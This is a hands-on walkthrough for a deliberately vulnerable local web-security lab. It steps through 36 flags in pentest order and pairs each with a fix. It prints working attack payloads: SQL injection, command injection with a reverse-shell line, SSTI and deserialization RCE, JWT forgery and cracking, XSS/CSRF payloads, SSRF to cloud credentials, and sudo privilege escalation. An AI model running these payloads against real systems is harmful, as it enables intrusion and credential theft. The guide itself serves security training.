# NULL//VOID — HARD MODE Full Walkthrough (core flags #1–#36)

A **teaching walkthrough**: you are handed one URL (`http://127.0.0.1:8080`) and nothing else.
This document takes you from that blank start, in the exact order a real pentester works, through
every flag in the **core hard-mode set (#1–#36)** — **how you'd discover it, how to exploit it, how
to escalate, and how to fix it.**

> The lab now ships **100 flags**. The 68 harder NIGHTMARE chains (#37–#104) are documented
> separately in [`NIGHTMARE-GUIDE.md`](NIGHTMARE-GUIDE.md) and [`DOMAIN-WALKTHROUGH.md`](DOMAIN-WALKTHROUGH.md);
> this file covers the foundational set you should master first.

> Run the lab in hard mode first: `HARD_MODE=true node server.js`. Scoreboard is separate
> (`data/neon-hard.db`). Hard mode removes all the easy give-aways (no `robots.txt`, no `.env`,
> no raw SQL errors), so you must *earn* every flag.

**The golden order** (memorise it — it works on any target):

```
0 SETUP        scope, proxy, notes file
1 RECON        what exists? what tech? what's hidden?
2 AUTH         break the login, forge/crack the token
3 ACCESS       reach data & files that aren't yours
4 INJECTION    make the SERVER run/parse your input
5 CLIENT-SIDE  make the VICTIM'S BROWSER run your input
6 LOGIC        race, negative numbers, trust bugs
7 API          endpoints with no UI
8 INFRA        SSRF→cloud, smuggling, cache poisoning
9 PRIVESC      web RCE → shell → root
10 REPORT      title, impact, steps, fix, severity
```

Each finding below uses one format: **Discover → Exploit → Flag → Escalate → Fix.**
Write every finding down *as you go* — a finding you didn't record didn't happen.

---

## Phase 0 — Setup (before you touch the target)

```bash
export T=http://127.0.0.1:8080          # one variable, reused everywhere
mkdir loot && cd loot                    # notes + evidence live here
# start Burp Suite (or mitmproxy) and point your browser's proxy at it
```
- **Kali-in-WSL note:** `127.0.0.1` inside WSL is *WSL's* loopback, not Windows. Either run
  `curl`/browser from **Windows**, or target the Windows host IP
  (`ip route show | grep default | awk '{print $3}'`) → `export T=http://<that-ip>:8080`.
- Keep a `findings.md` open. One heading per finding, filled in with the format above.

---

## Phase 1 — Recon (you only have a URL)

**Fingerprint the stack.**
```bash
curl -sI $T/                 # headers: X-Powered-By, Server, Set-Cookie (is it HttpOnly?)
whatweb $T                   # tech guess: Express, EJS, etc.
```
What you learn here: it's **Express** and the `session` cookie is a **JWT** that is **not HttpOnly**
(JavaScript can read it — remember this for XSS later).

**Map every page a human can reach.** Click the nav: `/manual /blog /search /downloads /login /register`.
Read page source on each (Ctrl-U) — devs leave comments.

**Force-browse for what's NOT linked** (this is where hard mode starts biting):
```bash
ffuf -u $T/FUZZ -w /usr/share/wordlists/dirb/common.txt -mc 200,301,302,401,403
gobuster dir -u $T -w /usr/share/wordlists/dirb/common.txt
```

### 🚩 #11 — Hidden debug API (forced browsing)
- **Discover:** fuzzing turns up an endpoint with no link anywhere in the UI.
- **Exploit:** `curl $T/api/v2/debug`
- **Flag:** `NEON{fuzz_th3_h1dd3n_4p1}` (returned in the JSON).
- **Escalate:** debug endpoints often leak build/version/uptime → fingerprint for known CVEs.
- **Fix:** never ship debug routes to prod; authenticate internal APIs; don't rely on "no link = secret".

> Hard mode has **no** `robots.txt` or `.env` to hand you paths — forced browsing is the only way in.
> Also note from `/labs`: there is a whole second tier of labs linked there once you're exploring.

---

## Phase 2 — Auth & Session (break the front door)

### 🚩 #3 — SQL injection login bypass
- **Discover:** on `/login`, a single quote in the username (`admin'`) changes behaviour (hard mode
  won't print the SQL error, but the login fails *differently* — a blind tell that input hits SQL).
- **Exploit:** username `admin'-- ` (trailing space), any password. Query becomes
  `SELECT * FROM users WHERE username='admin'-- ' AND password='...'` → password check commented out.
  `' OR 1=1-- ` logs you in as the first user.
- **Flag:** `NEON{sql_1nj3ct10n_byp4ss}`
- **Escalate:** you're now admin in the UI; next forge a token so it *stays* admin (see #16).
- **Fix:** parameterized queries (`WHERE username=? AND password=?`), hashed passwords, no raw errors.

### 🚩 #2 — Default credentials
- **Discover:** `/login` page source has `<!-- dev note: test account guest/guest ... -->`.
- **Exploit:** log in as `guest / guest`; the flag is in that account's dashboard private note.
- **Flag:** `NEON{d3fault_cr3ds_ftw}`
- **Fix:** remove test accounts before release; strip template comments; enforce a password policy.

### 🚩 #9 — Username enumeration + password spray
- **Discover:** `/login` says *"no such operative"* vs *"that operative exists, but…"* — two different
  errors leak which usernames are real. The "Meet the team" blog post names `k.tanaka` and says he
  "loves bright days, sunlight" (a password hint).
- **Exploit:**
  ```bash
  hydra -l k.tanaka -P /usr/share/wordlists/rockyou.txt $T_HOST -s 8080 \
    http-post-form "/login:username=^USER^&password=^PASS^:Nope"
  ```
  Password: `sunshine`. Flag is in his dashboard note.
- **Flag:** `NEON{us3r_3num_and_spr4y}`
- **Fix:** one generic error for all failures; rate-limit; lockout; MFA; ban common passwords.

### 🚩 #16 — JWT secret crack (no secret leaked)
- **Discover:** your `session` cookie is a JWT (`xxx.yyy.zzz`). Decode the middle part → it carries
  `"role":"user"`. In hard mode the secret is **not** in any file — you must crack it.
- **Exploit:**
  ```bash
  echo '<your.jwt.here>' > token.txt
  hashcat -m 16500 token.txt /usr/share/wordlists/rockyou.txt   # -> secret = butterfly
  jwt_tool <token> -T -S hs256 -p butterfly                     # edit role -> admin
  ```
  Replace the cookie, open `/admin`.
- **Flag:** `NEON{cr4ck3d_th3_jwt_s3cr3t}`
- **Escalate:** admin panel lists every user + password hash → pivot to other accounts.
- **Fix:** long random secret from a secrets manager; **load the role from the DB, never the token.**

### 🚩 #36 — JWT `alg:none` confusion
- **Discover:** a legacy endpoint, `/api/whoami` (see `/legacy`), decodes a bearer JWT.
- **Exploit:** forge an **unsigned** token — header `{"alg":"none"}`, empty signature:
  ```bash
  H=$(printf '{"alg":"none","typ":"JWT"}' | base64 | tr '+/' '-_' | tr -d '=')
  P=$(printf '{"sub":1,"role":"admin"}'  | base64 | tr '+/' '-_' | tr -d '=')
  curl -s $T/api/whoami -H "Authorization: Bearer $H.$P."
  ```
- **Flag:** `NEON{jwt_4lg_n0n3_byp4ss}`
- **Fix:** pin the accepted algorithm server-side; reject `none`; verify the signature.

### 🚩 #15 — Mass assignment (register as admin)
- **Discover:** the `/register` form only asks for username+password — but the handler blindly copies
  any `role` field from the body.
- **Exploit:**
  ```bash
  curl -c j.txt --data "username=pwned&password=x&role=admin" $T/register
  curl -b j.txt $T/admin
  ```
- **Flag:** `NEON{m4ss_4ss1gn_t0_4dm1n}`
- **Fix:** never bind request fields wholesale; explicitly set `role='user'`; allow-list writable fields.

---

## Phase 3 — Access Control (reach what isn't yours)

### 🚩 #6 — IDOR
- **Discover:** logged in, your profile URL is `/profile?id=<your id>`. Change the number.
- **Exploit:** `/profile?id=1` → you read the admin's private record (and note).
- **Flag:** `NEON{1d0r_r00t_d14ry}`
- **Escalate:** the admin note hints at the JWT weakness (ties into #16).
- **Fix:** server-side check — a user may read only their own record unless they're admin.

### 🚩 #7 — Path traversal
- **Discover:** `/download?file=<name>` serves files. Try climbing out with `../`.
- **Exploit:** `curl "$T/download?file=../flag_traversal.txt"` (on Linux, `../../../../etc/passwd`).
- **Flag:** `NEON{d0t_d0t_sl4sh_w1n}`
- **Fix:** `path.basename()` or an allow-list of IDs; verify the resolved path stays inside the folder.

### 🚩 #26 — Local File Inclusion
- **Discover:** the knowledge base `/view?page=about` loads a file by name off disk.
- **Exploit:** `curl "$T/view?page=../flag_lfi.txt"`
- **Flag:** `NEON{lf1_1nclud3d_th3_s3cr3t}`
- **Escalate:** on a real box, read `config`, source, or secrets via `../`.
- **Fix:** allow-list page names; resolve and confirm the path stays under the pages folder.

---

## Phase 4 — Injection (make the SERVER run/parse your input)

### 🚩 #12 — Blind (boolean) SQL injection
- **Discover:** `/api/lookup?handle=x` returns only `{"exists":true|false}` — no data, no errors.
- **Exploit (the oracle):**
  ```bash
  curl "$T/api/lookup?handle=x' OR '1'='1"     # exists:true
  curl "$T/api/lookup?handle=x' AND '1'='2"    # exists:false
  ```
  Extract the hidden `svc.metrics` account's note one char at a time, or automate:
  ```bash
  sqlmap -u "$T/api/lookup?handle=x" -p handle --technique=B --dump -T users
  ```
- **Flag:** `NEON{bl1nd_but_n0t_s4f3}` (in the `svc.metrics` private note).
- **Fix:** parameterized queries; return identical responses regardless of row existence.

### 🚩 #13 — OS command injection
- **Discover:** `/tools` pings a host you supply. A shell metacharacter leaks.
- **Exploit:** `curl "$T/tools/net?host=127.0.0.1;cat%20cmdi_flag.txt"`
  (Windows host: `host=127.0.0.1%20%26%20type%20cmdi_flag.txt`).
- **Flag:** `NEON{rc3_v14_c0mm4nd_1nj}`
- **Escalate:** this is RCE — spawn a reverse shell (`;bash -i >& /dev/tcp/you/4444 0>&1`).
- **Fix:** never pass input to a shell; `execFile`/spawn with an argument array; validate the host.

### 🚩 #21 — SSTI (template injection = RCE)
- **Discover:** `/preview` renders your text as a live template. Input `<%= 7*7 %>` → prints `49`
  (not the literal) — a dead giveaway your input runs server-side.
- **Exploit:** `<%= global.process.mainModule.require('child_process').execSync('id') %>`
- **Flag:** `NEON{ss71_1s_rc3_1n_d1sgu1s3}`
- **Escalate:** full RCE — **this is the web entry point for the Docker privesc chain (#25).**
- **Fix:** never render user input as a template; sandbox/allow-list; escape on output.

### 🚩 #22 — XXE (XML external entity)
- **Discover:** `/xml` parses XML you paste and resolves entities.
- **Exploit:**
  ```
  <!DOCTYPE r [<!ENTITY x SYSTEM "flag_xxe.txt">]><r>&x;</r>
  ```
  (real target: `SYSTEM "file:///etc/passwd"`).
- **Flag:** `NEON{xx3_r34d_my_f1l3s}`
- **Escalate:** XXE reads arbitrary files and can reach internal URLs (blind XXE → SSRF).
- **Fix:** disable DTDs/external entities in the parser.

### 🚩 #35 — Insecure deserialization → RCE
- **Discover:** `/session/restore` deserializes a JSON "session blob" (node-serialize style).
- **Exploit:** `{"rce":"_$$ND_FUNC$$_function(){return 1}()"}` — the trailing `()` self-executes on parse.
- **Flag:** `NEON{n0d3_d3s3r14l1z3_t0_rc3}`
- **Escalate:** swap the body for `require('child_process').execSync('id')` → RCE.
- **Fix:** never `eval` serialized data; use plain JSON; sign/verify any blob you must accept.

---

## Phase 5 — Client-Side (make the VICTIM'S browser run your input)

### 🚩 #5 — Stored XSS
- **Discover:** blog comments render unescaped.
- **Exploit:** post a comment `<img src=x onerror=alert(document.cookie)>`, reload the post.
  The session cookie is **not HttpOnly** (seen in Phase 1) → a real attacker steals sessions.
- **Flag:** `NEON{st0r3d_xss_gr4ff1t1}`
- **Fix:** escape on output; sanitize (DOMPurify); set `HttpOnly`; add CSP.

### 🚩 #17 — Reflected XSS, filter bypass
- **Discover:** `/search?q=` reflects your input, but a filter strips `<script>`.
- **Exploit:** use an event handler instead: `/search?q=<svg onload=alert(1)>` or `<img src=x onerror=alert(1)>`.
- **Flag:** `NEON{f1lt3r_byp4ss3d_svg}`
- **Fix:** encode on output; allow-list, don't blocklist tags; add CSP.

### 🚩 #18 — Malicious file upload (stored XSS)
- **Discover:** `/upload` keeps your filename + real content-type, and serves uploads inline.
- **Exploit:**
  ```bash
  printf '<svg xmlns="http://www.w3.org/2000/svg" onload="alert(document.cookie)"></svg>' > pwn.svg
  curl -F "file=@pwn.svg;type=image/svg+xml" $T/upload       # note the returned /uploads/... URL
  ```
  Open that `/uploads/...` URL in a browser → the SVG script runs in the lab's origin.
- **Flag:** `NEON{up10ad3d_svg_pwn3d}`
- **Fix:** validate content (not extension); strip SVG scripts; serve uploads from a separate origin
  with `Content-Disposition: attachment` and a strict CSP.

### 🚩 #19 — CSRF (no token, state-changing GET)
- **Discover:** `/account` changes your email with **no CSRF token**, and even accepts a plain GET.
- **Exploit:** a victim who is logged in just has to load, on any other site,
  `<img src="http://127.0.0.1:8080/account/email?email=attacker@evil.test">` — their browser sends
  the cookie, the change happens with no same-site Referer.
- **Flag:** `NEON{csrf_n0_t0k3n_n0_pr0bl3m}`
- **Fix:** CSRF tokens (or SameSite=strict); never change state on GET.

### 🚩 #20 — Open redirect
- **Discover:** `/go?next=` sends you onward without checking where.
- **Exploit:** `/go?next=https://evil.test&redirect=1` → 302 off-site (phishing uses the trusted domain).
- **Flag:** `NEON{0p3n_r3d1r3ct_t0_3v1l}`
- **Fix:** allow-list redirect targets; only permit relative paths.

### 🚩 #31 — Clickjacking
- **Discover:** no `X-Frame-Options` / `frame-ancestors` anywhere → any site can iframe the lab.
- **Exploit:** `curl -H "Sec-Fetch-Dest: iframe" $T/api/clickjack` (or load `/labs/clickjack`).
- **Flag:** `NEON{cl1ckj4ck3d_n0_x_fr4m3}`
- **Fix:** send `X-Frame-Options: DENY` or CSP `frame-ancestors 'none'`.

---

## Phase 6 — Logic & Trust (bugs no scanner finds)

### 🚩 #28 — Race condition (TOCTOU double-spend)
- **Discover:** `/redeem?code=FREE2077` is "single-use" — but check and update aren't atomic.
- **Exploit:** fire many requests at once:
  ```bash
  curl $T/redeem/reset
  for i in $(seq 30); do curl -s "$T/redeem?code=FREE2077" & done; wait
  ```
- **Flag:** `NEON{r4c3_d0ubl3_sp3nd_c0up0n}`
- **Fix:** atomic DB update / row lock / unique constraint on redemption.

### 🚩 #29 — Business logic (negative quantity)
- **Discover:** `/shop` multiplies price × quantity with no "qty > 0" check.
- **Exploit:** `/shop/reset`, then buy a **negative** quantity to refund yourself a fortune, then buy
  the item you couldn't afford: `/shop?item=sticker&qty=-999999` → `/shop?item=root_access&qty=1`.
- **Flag:** `NEON{l0g1c_g035_n3g4t1v3}`
- **Fix:** validate quantity and recompute price/total server-side.

### 🚩 #24 — Prototype pollution
- **Discover:** `/prefs` base64-decodes a `prefs` cookie and merges it with a naive recursive merge.
- **Exploit:** set cookie `prefs` = base64 of `{"__proto__":{"isAdmin":true}}`, reload `/prefs`.
  ```bash
  printf '{"__proto__":{"isAdmin":true}}' | base64    # -> use as the prefs cookie value
  ```
- **Flag:** `NEON{pr0t0_p0llut10n_4dm1n}`
- **Fix:** guard against `__proto__`/`constructor`/`prototype` keys; use `Object.create(null)` / Maps.

### 🚩 #27 — Weak password reset token
- **Discover:** `/reset?user=` emails a token that is just `sha1(username)[:10]` — no secret, no expiry.
- **Exploit:** compute any user's token yourself:
  ```bash
  TOK=$(printf admin | sha1sum | cut -c1-10); curl "$T/reset?user=admin&token=$TOK"
  ```
- **Flag:** `NEON{w34k_r3s3t_t0k3n_gu3ss3d}`
- **Fix:** random, secret, single-use, expiring tokens tied to the account.

### 🚩 #23 — CORS misconfiguration
- **Discover:** `/api/userinfo` reflects any `Origin` *and* sets `Allow-Credentials: true`.
- **Exploit:** `curl $T/api/userinfo -H "Origin: https://evil.test"` → evil.test can read it with cookies.
- **Flag:** `NEON{c0rs_l3ts_3v1l_r34d}`
- **Fix:** allow-list exact origins; never reflect Origin with credentials enabled.

### 🚩 #30 — GraphQL introspection leak
- **Discover:** `/graphql` has introspection on. Enumerate the schema, find a hidden field.
- **Exploit:**
  ```bash
  curl -s $T/graphql -H "content-type: application/json" --data '{"query":"{ __schema { types { name fields { name } } } }"}'
  curl -s $T/graphql -H "content-type: application/json" --data '{"query":"{ secretFlag }"}'
  ```
- **Flag:** `NEON{gr4phql_1ntr0sp3ct_l34k}`
- **Fix:** disable introspection in prod; authorize per-field; don't expose secret fields.

---

## Phase 7 — Infra & Advanced

### 🚩 #14 — SSRF to an internal service
- **Discover:** `/import?url=` makes the **server** fetch any URL you give it.
- **Exploit:** point it at a service only the server can reach:
  `curl "$T/api/import?url=http://127.0.0.1:9099/metrics"`
- **Flag:** `NEON{ssrf_t0_1nt3rn4l_s3rv1c3}`
- **Fix:** allow-list destinations; block private/loopback ranges; drop redirects; no raw passthrough.

### 🚩 #32 — SSRF → cloud metadata (IMDS)
- **Discover:** same import feature, but aimed at the cloud instance-metadata service (link-local IP).
- **Exploit:**
  `curl "$T/api/import?url=http://127.0.0.1:1338/latest/meta-data/iam/security-credentials/nullvoid-role"`
- **Flag:** `NEON{ssrf_t0_1md5_cr3d_th3ft}`
- **Escalate:** those are IAM credentials — on a real cloud box this is account takeover.
- **Fix:** IMDSv2 (session-token), egress firewall, SSRF allow-list.

### 🚩 #33 — HTTP request smuggling (CL.TE)
- **Discover:** `/smuggle` emulates a front-end that trusts `Content-Length` and a back-end that trusts
  `Transfer-Encoding: chunked` — they disagree about where a request ends.
- **Exploit:** send a raw request with **both** headers and a second request hidden after `0\r\n\r\n`:
  ```
  POST / HTTP/1.1
  Host: nullvoid.local
  Content-Length: 6
  Transfer-Encoding: chunked

  0

  GET /admin HTTP/1.1
  X: x
  ```
- **Flag:** `NEON{d3sync_cl_t3_smuggl3d}`
- **Fix:** make front-end and back-end agree; reject messages with both CL and TE.

### 🚩 #34 — Web cache poisoning
- **Discover:** `/cached` reflects `X-Forwarded-Host` in the page, but the cache key ignores that header.
- **Exploit:**
  ```bash
  curl $T/cached/reset
  curl $T/cached -H "X-Forwarded-Host: evil.test"   # MISS — caches the poisoned host
  curl $T/cached                                     # HIT — everyone now gets evil.test
  ```
- **Flag:** `NEON{c4ch3_p01s0n3d_x_fwd_h0st}`
- **Fix:** include every reflected input in the cache key, or don't reflect untrusted headers.

---

## Phase 8 — Privilege Escalation (web RCE → shell → root)

### 🚩 #25 — Root on the box (Docker)
Build and run the container (`docker compose up --build`), then chain:

1. **Get RCE as the web user** via SSTI (#21) or the ping tool (#13):
   ```
   /preview  tpl = <%= global.process.mainModule.require('child_process').execSync('id').toString() %>
   # -> uid=1001(nvapp)
   ```
2. **Enumerate sudo rights:**
   ```
   sudo -n -l          # (nvapp) NOPASSWD: /usr/local/bin/cleanup.sh
   ls -l /usr/local/bin/cleanup.sh   # -rwxrwxrwx  <- world-writable!
   ```
3. **Rewrite the root-run script, then run it as root:**
   ```bash
   echo 'cat /root/root_flag.txt' > /usr/local/bin/cleanup.sh
   sudo -n /usr/local/bin/cleanup.sh
   ```
- **Flag:** `NEON{r00t_0n_th3_b0x_v14_sud0}`
- **Fix:** no world-writable files in sudo rules; pin absolute, root-owned scripts; least privilege.

---

## Phase 9 — Write the Report (the part interviews actually grade)

For **every** flag above, turn your notes into a finding. Use this skeleton:

```
### <Title> — e.g. "SQL Injection in /login allows authentication bypass"
Severity:     Critical / High / Medium / Low   (CVSS if asked)
Affected:     <URL / parameter>
Summary:      One sentence a manager understands.
Steps to      1. ...
reproduce:    2. ...   (exact requests/payloads — copy from your notes)
Impact:       What an attacker gains (data, accounts, RCE, money).
Evidence:     request/response snippet or screenshot.
Remediation:  The one-line fix from this doc.
```

**Severity cheat-sheet for this lab:**
- *Critical:* RCE (#13, #21, #35, #25), auth bypass (#3), JWT forge/crack (#16, #36, #15).
- *High:* IDOR (#6), LFI/traversal (#7, #26), SSRF (#14, #32), stored XSS (#5, #18), XXE (#22),
  blind SQLi (#12), mass assignment (#15).
- *Medium:* reflected XSS (#17), CSRF (#19), CORS (#23), prototype pollution (#24), weak reset (#27),
  open redirect (#20), smuggling (#33), cache poisoning (#34), business logic/race (#28, #29),
  GraphQL leak (#30).
- *Low/Info:* clickjacking (#31), verbose recon endpoints (#11).

**The motion to internalise:** *given a URL → fingerprint → map → force-browse → break auth → escalate
access → inject → attack the client → abuse logic → pivot through SSRF/infra → get root → write it up.*
Same order, every target. The lab just lets you rehearse it until it's muscle memory.

---

*Spoiler exploit one-liners per flag also live in `SOLUTIONS.md`; the repeatable process lives in
`PENTEST-METHODOLOGY.md`. This file is the guided tour that connects the two.*
